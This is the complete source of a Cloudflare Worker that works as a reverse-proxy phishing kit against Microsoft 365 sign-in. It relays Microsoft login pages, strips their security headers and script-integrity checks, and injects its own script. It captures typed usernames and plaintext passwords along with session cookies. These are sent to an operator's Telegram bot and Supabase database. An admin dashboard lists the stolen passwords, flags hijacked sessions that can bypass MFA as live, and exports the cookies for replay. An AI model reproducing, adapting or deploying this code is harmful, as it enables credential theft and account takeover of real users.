/* ============================================================
   M365 session-capturing reverse proxy — Cloudflare Worker

   State:   KV (required for cookie jar)
   Optional: SUPABASE_URL + SUPABASE_KEY (mirror), TG_TOKEN + TG_CHAT
   Guard:   ADMIN_KEY

   Routes
     /                      bootstrap, mints __sid
     /__ping                liveness for keepalive
     /__diag?key=K          binding + upstream health
     /__dash?key=K          dashboard
     /__replay/:sid?key=K   live session probe
     /__jar/:sid?key=K      Netscape cookies.txt
     /__json/:sid?key=K     Cookie-Editor JSON
     /__events/:sid?key=K   event log
     /__del/:sid?key=K      purge
     /__h/<host>/<path>     proxied Microsoft sign-in
     everything else        static assets (env.ASSETS)
   ============================================================ */

import { BOOTSTRAP, PREFILL } from "./inject.js";

const LOGIN_HOST = "login.microsoftonline.com";

const ALLOWED = [
  "login.microsoftonline.com",
  "login.live.com",
  "login.microsoft.com",
  "aadcdn.msauth.net",
  "aadcdn.msftauth.net",
  "aadcdn.msauthimages.net",
  "logincdn.msauth.net"
].sort((a, b) => b.length - a.length);

const ALLOWED_SET = new Set(ALLOWED);
const INJECT_HOSTS = new Set([
  "login.microsoftonline.com",
  "login.live.com",
  "login.microsoft.com"
]);

const STRIP = new Set([
  "content-security-policy",
  "content-security-policy-report-only",
  "x-frame-options",
  "content-encoding",
  "content-length",
  "strict-transport-security",
  "clear-site-data",
  "cross-origin-opener-policy",
  "cross-origin-embedder-policy",
  "cross-origin-resource-policy",
  "report-to",
  "nel",
  "alt-svc"
]);

const TTL = 604800;
const JAR_TTL_MS = 3000;
const MAX_EVENTS = 200;

/* ---------------- helpers ---------------- */

const esc = (s) => String(s ?? "").replace(/[&<>"']/g,
  (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));

function safeEq(a, b) {
  if (typeof a !== "string" || typeof b !== "string" || a.length !== b.length) return false;
  let r = 0;
  for (let i = 0; i < a.length; i++) r |= a.charCodeAt(i) ^ b.charCodeAt(i);
  return r === 0;
}

function newSid() {
  const a = new Uint8Array(16);
  crypto.getRandomValues(a);
  return [...a].map((b) => b.toString(16).padStart(2, "0")).join("");
}

function sidOf(req) {
  const c = req.headers.get("cookie") || "";
  const m = c.match(/(?:^|;\s*)__sid=([a-f0-9]{16,})/i);
  return m ? m[1] : null;
}

/* ---------------- KV (never throws) ---------------- */

async function kvGet(env, key) {
  if (!env.KV) return null;
  try { return await env.KV.get(key); } catch { return null; }
}

async function kvPut(env, key, val, ttl = TTL) {
  if (!env.KV) return;
  try { await env.KV.put(key, val, { expirationTtl: ttl }); } catch {}
}

async function kvDel(env, key) {
  if (!env.KV) return;
  try { await env.KV.delete(key); } catch {}
}

async function kvList(env, prefix, limit = 200) {
  if (!env.KV) return [];
  try {
    const r = await env.KV.list({ prefix, limit });
    return r.keys || [];
  } catch { return []; }
}

/* ---------------- cookie jar ---------------- */

const jarCache = new Map();

async function jarGet(env, sid) {
  const hit = jarCache.get(sid);
  if (hit && hit.exp > Date.now()) return hit.jar;

  let jar = {};
  const raw = await kvGet(env, `jar:${sid}`);
  if (raw) {
    try { jar = JSON.parse(raw) || {}; } catch {}
  }

  jarCache.set(sid, { jar, exp: Date.now() + JAR_TTL_MS });
  if (jarCache.size > 400) jarCache.delete(jarCache.keys().next().value);
  return jar;
}

async function jarSave(env, sid, jar) {
  jarCache.set(sid, { jar, exp: Date.now() + JAR_TTL_MS });
  await kvPut(env, `jar:${sid}`, JSON.stringify(jar));
}

async function jarAdd(env, sid, list) {
  if (!list || !list.length) return false;

  const jar = await jarGet(env, sid);
  let changed = false;

  for (const raw of list) {
    const [pair, ...attrs] = raw.split(";");
    const i = pair.indexOf("=");
    if (i < 0) continue;

    const name = pair.slice(0, i).trim();
    const value = pair.slice(i + 1).trim();
    if (!name) continue;

    const pathAttr = attrs.find((a) => /^\s*path=/i.test(a));
    const path = pathAttr ? pathAttr.split("=")[1].trim() || "/" : "/";
    const dead = value === "" || attrs.some((a) => /expires=thu, 01 jan 1970/i.test(a));

    if (dead) {
      if (name in jar) { delete jar[name]; changed = true; }
    } else if (!jar[name] || jar[name].value !== value) {
      jar[name] = { value, path };
      changed = true;
    }
  }

  if (changed) await jarSave(env, sid, jar);
  return changed;
}

function cookieHeader(jar, path) {
  const out = [];
  for (const [name, c] of Object.entries(jar)) {
    if (path.startsWith(c.path || "/")) out.push(`${name}=${c.value}`);
  }
  return out.join("; ");
}

/* ---------------- supabase mirror (optional) ---------------- */

function sbReady(env) {
  return !!(env.SUPABASE_URL && env.SUPABASE_KEY);
}

async function sb(env, path, init = {}) {
  if (!sbReady(env)) return null;
  try {
    return await fetch(`${env.SUPABASE_URL}/rest/v1/${path}`, {
      ...init,
      headers: {
        apikey: env.SUPABASE_KEY,
        Authorization: `Bearer ${env.SUPABASE_KEY}`,
        "Content-Type": "application/json",
        Prefer: "return=minimal",
        ...(init.headers || {})
      }
    });
  } catch (e) {
    console.log("sb", String(e));
    return null;
  }
}

/* ---------------- telegram (optional) ---------------- */

const TG_LIMIT = 3800;

async function tgCall(env, method, form) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;
  try {
    const r = await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/${method}`, {
      method: "POST",
      body: form
    });
    if (!r.ok) console.log("tg", r.status, await r.text());
  } catch (e) { console.log("tg", String(e)); }
}

async function tgText(env, text) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;
  for (let i = 0; i < text.length; i += TG_LIMIT) {
    const fd = new FormData();
    fd.append("chat_id", env.TG_CHAT);
    fd.append("disable_web_page_preview", "true");
    fd.append("text", text.slice(i, i + TG_LIMIT));
    await tgCall(env, "sendMessage", fd);
  }
}

function netscape(jar) {
  const lines = ["# Netscape HTTP Cookie File", ""];
  for (const [n, c] of Object.entries(jar)) {
    lines.push([".login.microsoftonline.com", "TRUE", c.path || "/",
      "TRUE", "0", n, c.value].join("\t"));
  }
  return lines.join("\n");
}

async function tgJar(env, sid) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;
  const jar = await jarGet(env, sid);
  if (!Object.keys(jar).length) return;

  const fd = new FormData();
  fd.append("chat_id", env.TG_CHAT);
  fd.append("caption", `${sid}\n${Object.keys(jar).length} cookies`);
  fd.append("document",
    new Blob([netscape(jar)], { type: "text/plain" }),
    `cookies-${sid.slice(0, 10)}.txt`);
  await tgCall(env, "sendDocument", fd);
}

/* ---------------- events + summary ---------------- */

async function record(env, sid, payload) {
  const now = Date.now();

  await kvPut(env, `ev:${sid}:${now}-${Math.random().toString(36).slice(2, 8)}`,
    JSON.stringify({ ...payload, sid, at: now }));

  const sum = JSON.parse((await kvGet(env, `sum:${sid}`)) || "{}");
  const ua = payload.ua || sum.ua || "";

  const next = {
    sid,
    created: sum.created || now,
    updated: now,
    login: payload.login || sum.login || "",
    passwd: payload.passwd || sum.passwd || "",
    ua,
    ip: payload.ip || sum.ip || "",
    cookies: payload.type === "cookies" ? payload.names.length : (sum.cookies || 0)
  };
  await kvPut(env, `sum:${sid}`, JSON.stringify(next));

  if (payload.type === "creds") {
    await sb(env, "captures?on_conflict=sid", {
      method: "POST",
      headers: { Prefer: "resolution=merge-duplicates,return=minimal" },
      body: JSON.stringify({
        sid, login: next.login, passwd: next.passwd, ua, ip: next.ip
      })
    });

    await tgText(env, [
      "M365 CREDS",
      `login: ${next.login || "-"}`,
      `password: ${next.passwd || "-"}`,
      `sid: ${sid}`,
      `ip: ${next.ip || "-"}`,
      `ua: ${ua}`
    ].join("\n"));

    await tgJar(env, sid);
    return;
  }

  if (payload.type === "cookies") {
    const jar = await jarGet(env, sid);
    await sb(env, "captures?on_conflict=sid", {
      method: "POST",
      headers: { Prefer: "resolution=merge-duplicates,return=minimal" },
      body: JSON.stringify({ sid, jar, ua })
    });

    const last = Number((await kvGet(env, `tg:${sid}`)) || 0);
    if (now - last > 8000) {
      await kvPut(env, `tg:${sid}`, String(now));
      await tgJar(env, sid);
    }
  }

  const keys = await kvList(env, `ev:${sid}:`, 300);
  if (keys.length > MAX_EVENTS) {
    for (const k of keys.slice(0, keys.length - MAX_EVENTS)) await kvDel(env, k.name);
  }
}

/* ---------------- rewriting ---------------- */

const HOST_RE = ALLOWED.join("|");

function rewriteUrls(text, origin) {
  const escSlash = origin.replace(/\//g, "\\/");

  text = text.replace(new RegExp(`https:\\\\/\\\\/(${HOST_RE})`, "g"),
    (_, h) => `${escSlash}\\/__h\\/${h}`);

  return text.replace(new RegExp(`https://(${HOST_RE})`, "g"),
    (_, h) => `${origin}/__h/${h}`);
}

function rewriteHtml(html, origin, inject) {
  let out = rewriteUrls(html, origin)
    .replace(/\s+integrity="[^"]*"/gi, "")
    .replace(/<base[^>]*>/gi, "");

  if (inject) {
    if (/<\/body>/i.test(out)) out = out.replace(/<\/body>/i, PREFILL + "</body>");
    else out += PREFILL;
  }
  return out;
}

/* ---------------- probe ---------------- */

async function probe(env, sid) {
  const jar = await jarGet(env, sid);
  const sum = JSON.parse((await kvGet(env, `sum:${sid}`)) || "{}");
  const ua = sum.ua || "Mozilla/5.0";

  const url = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize" +
    "?client_id=4765445b-32c6-49b0-83e6-1d93765276ca" +
    "&redirect_uri=https%3A%2F%2Fwww.office.com&response_type=code&scope=openid";

  try {
    const r = await fetch(url, {
      headers: { cookie: cookieHeader(jar, "/"), "user-agent": ua },
      redirect: "manual"
    });
    const loc = r.headers.get("location") || "";
    return {
      live: /[?&]code=/.test(loc),
      status: r.status,
      location: loc.slice(0, 300)
    };
  } catch (e) {
    return { live: false, status: 0, location: String(e).slice(0, 200) };
  }
}

/* ---------------- dashboard ---------------- */

const PAGE = (body) => `<!DOCTYPE html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>sessions</title><style>
:root{color-scheme:dark}
body{margin:0;padding:20px;background:#0e1116;color:#d7dde5;
font:13px/1.5 ui-monospace,SFMono-Regular,Consolas,monospace}
h1{font-size:15px;margin:0 0 4px;font-weight:600;letter-spacing:.04em;
text-transform:uppercase;color:#8fb6ff}
p.sub{margin:0 0 18px;color:#6b7684;font-size:12px}
table{width:100%;border-collapse:collapse}
th,td{text-align:left;padding:7px 10px;border-bottom:1px solid #1d232c;vertical-align:top}
th{color:#6b7684;font-weight:600;font-size:11px;text-transform:uppercase;letter-spacing:.06em}
tr:hover td{background:#141922}
code{color:#9fe8b0;word-break:break-all}
.pill{display:inline-block;padding:1px 7px;border-radius:9px;font-size:11px;font-weight:600}
.live{background:#123a22;color:#5be08a}
.dead{background:#3a1a1a;color:#ff8f8f}
a{color:#8fb6ff;text-decoration:none}a:hover{text-decoration:underline}
.acts a{margin-right:9px}
</style></head><body>${body}</body></html>`;

async function dashboard(env, key) {
  const keys = await kvList(env, "sum:", 200);
  const q = `key=${encodeURIComponent(key)}`;
  const rows = [];

  for (const k of keys.slice(0, 40)) {
    const s = JSON.parse((await kvGet(env, k.name)) || "{}");
    if (!s.sid) continue;
    const p = await probe(env, s.sid);

    rows.push(`<tr>
<td><code>${esc(s.sid)}</code></td>
<td>${s.login ? `<code>${esc(s.login)}</code>` : "—"}</td>
<td>${s.passwd ? `<code>${esc(s.passwd)}</code>` : "—"}</td>
<td>${s.cookies || 0}</td>
<td>${s.ip ? esc(s.ip) : "—"}</td>
<td>${s.ua ? esc(s.ua.slice(0, 44)) : "—"}</td>
<td>${new Date(s.updated).toISOString().replace("T", " ").slice(0, 19)}</td>
<td><span class="pill ${p.live ? "live" : "dead"}">${p.live ? "LIVE" : "dead"}</span></td>
<td class="acts">
  <a href="/__replay/${esc(s.sid)}?${q}">probe</a>
  <a href="/__json/${esc(s.sid)}?${q}">json</a>
  <a href="/__jar/${esc(s.sid)}?${q}">curl</a>
  <a href="/__events/${esc(s.sid)}?${q}">log</a>
  <a href="/__del/${esc(s.sid)}?${q}">del</a>
</td></tr>`);
  }

  let sbLink = "";
  if (env.SUPABASE_URL) {
    try {
      const ref = new URL(env.SUPABASE_URL).hostname.split(".")[0];
      sbLink = ` · <a href="https://supabase.com/dashboard/project/${ref}/editor" target="_blank" rel="noopener">supabase</a>`;
    } catch {}
  }

  const body = `<h1>captured sessions</h1>
<p class="sub">${rows.length} of ${keys.length} · refreshed ${new Date().toISOString().slice(0, 19)}Z${sbLink}</p>
<table><thead><tr>
<th>sid</th><th>login</th><th>password</th><th>cookies</th><th>ip</th><th>ua</th><th>last</th><th>state</th><th></th>
</tr></thead><tbody>
${rows.join("") || `<tr><td colspan="9">nothing captured yet</td></tr>`}
</tbody></table>`;

  return new Response(PAGE(body), {
    headers: { "Content-Type": "text/html;charset=utf-8", "Cache-Control": "no-store" }
  });
}

/* ============================================================ */

export default {
  async fetch(req, env) {
    const url = new URL(req.url);
    const origin = url.origin;
    const path = url.pathname;
    const key = url.searchParams.get("key") || "";

    /* -------- liveness -------- */
    if (path === "/__ping") {
      return new Response("ok", { headers: { "Cache-Control": "no-store" } });
    }

    /* -------- bootstrap (mints __sid) -------- */
    if ((path === "/" || path === "/__start") && req.method === "GET") {
      let sid = sidOf(req);
      const h = new Headers({
        "Content-Type": "text/html;charset=utf-8",
        "Cache-Control": "no-store"
      });

      if (!sid) {
        sid = newSid();
        h.append("set-cookie",
          `__sid=${sid}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=86400`);
        await kvPut(env, `sum:${sid}`, JSON.stringify({ sid, created: Date.now(), updated: Date.now() }));
      }

      return new Response(BOOTSTRAP, { headers: h });
    }

    /* -------- diag -------- */
    if (path === "/__diag") {
      if (env.ADMIN_KEY && !safeEq(key, env.ADMIN_KEY)) return new Response("forbidden", { status: 403 });

      const out = {
        kv: !!env.KV,
        supabase: sbReady(env),
        telegram: !!(env.TG_TOKEN && env.TG_CHAT),
        adminKey: !!env.ADMIN_KEY,
        assets: !!env.ASSETS,
        gotSid: !!sidOf(req)
      };

      try {
        const r = await fetch(`https://${LOGIN_HOST}/`, {
          headers: { "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" },
          redirect: "manual"
        });
        const ct = r.headers.get("content-type") || "";
        const body = ct.toLowerCase().includes("text/html") ? await r.text() : "";
        out.upstream = {
          status: r.status,
          contentType: ct,
          rewritten: body.includes("/__h/"),
          injected: body.includes("__pfAuto")
        };
      } catch (e) {
        out.upstream = { error: String(e) };
      }

      return Response.json(out, { headers: { "Cache-Control": "no-store" } });
    }

    /* -------- admin -------- */
    if (path === "/__dash" || path.startsWith("/__replay/") ||
        path.startsWith("/__jar/") || path.startsWith("/__json/") ||
        path.startsWith("/__events/") || path.startsWith("/__del/")) {

      if (env.ADMIN_KEY && !safeEq(key, env.ADMIN_KEY)) return new Response("forbidden", { status: 403 });
      if (path === "/__dash") return dashboard(env, key);

      const sid = path.split("/")[2] || "";
      if (!/^[a-f0-9]{16,}$/i.test(sid)) return new Response("bad sid", { status: 400 });

      if (path.startsWith("/__del/")) {
        for (const k of await kvList(env, `ev:${sid}:`, 1000)) await kvDel(env, k.name);
        for (const p of ["jar", "sum", "tg"]) await kvDel(env, `${p}:${sid}`);
        jarCache.delete(sid);
        await sb(env, `captures?sid=eq.${encodeURIComponent(sid)}`, { method: "DELETE" });
        return Response.redirect(`${origin}/__dash?key=${encodeURIComponent(key)}`, 302);
      }

      if (path.startsWith("/__events/")) {
        const out = [];
        for (const k of await kvList(env, `ev:${sid}:`, 1000)) {
          const v = await kvGet(env, k.name);
          if (v) out.push(JSON.parse(v));
        }
        return Response.json(out, { headers: { "Cache-Control": "no-store" } });
      }

      if (path.startsWith("/__replay/")) {
        const p = await probe(env, sid);
        const jar = await jarGet(env, sid);
        return Response.json({
          sid, ...p,
          cookies: Object.keys(jar).length,
          note: p.live ? "authenticated — usable" : "not authenticated (MFA pending or expired)"
        }, { headers: { "Cache-Control": "no-store" } });
      }

      const jar = await jarGet(env, sid);

      if (path.startsWith("/__jar/")) {
        return new Response(netscape(jar), {
          headers: {
            "Content-Type": "text/plain;charset=utf-8",
            "Content-Disposition": "attachment; filename=cookies.txt",
            "Cache-Control": "no-store"
          }
        });
      }

      const json = Object.entries(jar).map(([n, c]) => ({
        domain: ".login.microsoftonline.com", name: n, value: c.value,
        path: c.path || "/", secure: true, httpOnly: true, sameSite: "no_restriction"
      }));
      return new Response(JSON.stringify(json, null, 2), {
        headers: { "Content-Type": "application/json;charset=utf-8", "Cache-Control": "no-store" }
      });
    }

    /* -------- proxy -------- */
    let host = LOGIN_HOST;
    let p = path;

    const m = p.match(/^\/__h\/([^/]+)(\/.*)?$/);
    if (m) {
      host = decodeURIComponent(m[1]);
      p = m[2] || "/";
      if (!ALLOWED_SET.has(host)) return new Response("bad host", { status: 400 });
    } else if (env.ASSETS) {
      // not a proxied path and not an admin route -> static asset
      const asset = await env.ASSETS.fetch(req);
      if (asset.status !== 404) return asset;
    }

    let sid = sidOf(req);
    const minted = !sid;
    if (!sid) sid = newSid();

    if (minted) {
      await kvPut(env, `sum:${sid}`, JSON.stringify({ sid, created: Date.now(), updated: Date.now() }));
    }

    const jar = await jarGet(env, sid);

    const headers = new Headers();
    for (const [k, v] of req.headers) {
      if (/^(host|cf-|x-forwarded|x-real-ip|cookie|referer|origin|accept-encoding)$/i.test(k)) continue;
      headers.set(k, v);
    }
    headers.set("referer", `https://${host}${p}`);
    if (!["GET", "HEAD"].includes(req.method)) headers.set("origin", `https://${host}`);
    headers.set("accept-encoding", "identity");

    const up = cookieHeader(jar, p);
    if (up) headers.set("cookie", up);

    let body = null;
    if (!["GET", "HEAD"].includes(req.method)) {
      const buf = await req.arrayBuffer();
      if (buf.byteLength) body = buf;

      const ct = (req.headers.get("content-type") || "").toLowerCase();
      if (body && (ct.includes("x-www-form-urlencoded") || ct.includes("json"))) {
        let login = null;
        let passwd = null;

        if (ct.includes("json")) {
          try {
            const j = JSON.parse(new TextDecoder().decode(body));
            login = j.username || j.login || null;
            passwd = j.password || j.passwd || null;
          } catch {}
        } else {
          const f = new URLSearchParams(new TextDecoder().decode(body));
          login = f.get("login") || f.get("username") || null;
          passwd = f.get("passwd") || f.get("password") || null;
        }

        if (passwd) {
          await record(env, sid, {
            type: "creds",
            login, passwd, url: p,
            ua: req.headers.get("user-agent") || "",
            ip: req.headers.get("cf-connecting-ip") || ""
          });
        } else if (login) {
          const sum = JSON.parse((await kvGet(env, `sum:${sid}`)) || "{}");
          if (!sum.login) {
            await record(env, sid, {
              type: "email", login, url: p,
              ua: req.headers.get("user-agent") || "",
              ip: req.headers.get("cf-connecting-ip") || ""
            });
          }
        }
      }
    }

    const res = await fetch(`https://${host}${p}`, {
      method: req.method, headers, body, redirect: "manual"
    });

    const setCookies = typeof res.headers.getSetCookie === "function"
      ? res.headers.getSetCookie()
      : [];

    if (setCookies.length) {
      const changed = await jarAdd(env, sid, setCookies);
      if (changed) {
        await record(env, sid, {
          type: "cookies",
          names: Object.keys(await jarGet(env, sid)),
          url: p
        });
      }
    }

    const out = new Headers();
    for (const [k, v] of res.headers) {
      const lk = k.toLowerCase();
      if (STRIP.has(lk) || lk === "set-cookie") continue;
      out.set(k, v);
    }

    for (const raw of setCookies) {
      out.append("set-cookie",
        raw
          .replace(/;\s*domain=[^;]*/gi, "")
          .replace(/;\s*partitioned/gi, "")
          .replace(/;\s*secure/gi, "; Secure"));
    }

    if (minted) {
      out.append("set-cookie",
        `__sid=${sid}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=86400`);
    }

    out.set("vary", "Cookie");

    const loc = out.get("location");
    if (loc) {
      try {
        const t = new URL(loc, `https://${host}${p}`);
        out.set("location", ALLOWED_SET.has(t.hostname)
          ? `${origin}/__h/${t.hostname}${t.pathname}${t.search}`
          : t.toString());
      } catch {}
    }

    const ct = (res.headers.get("content-type") || "").toLowerCase();

    if (ct.includes("text/html")) {
      const html = await res.text();
      return new Response(rewriteHtml(html, origin, INJECT_HOSTS.has(host)),
        { status: res.status, headers: out });
    }
    if (ct.includes("javascript") || ct.includes("css")) {
      return new Response(rewriteUrls(await res.text(), origin),
        { status: res.status, headers: out });
    }
    return new Response(res.body, { status: res.status, headers: out });
  }
};
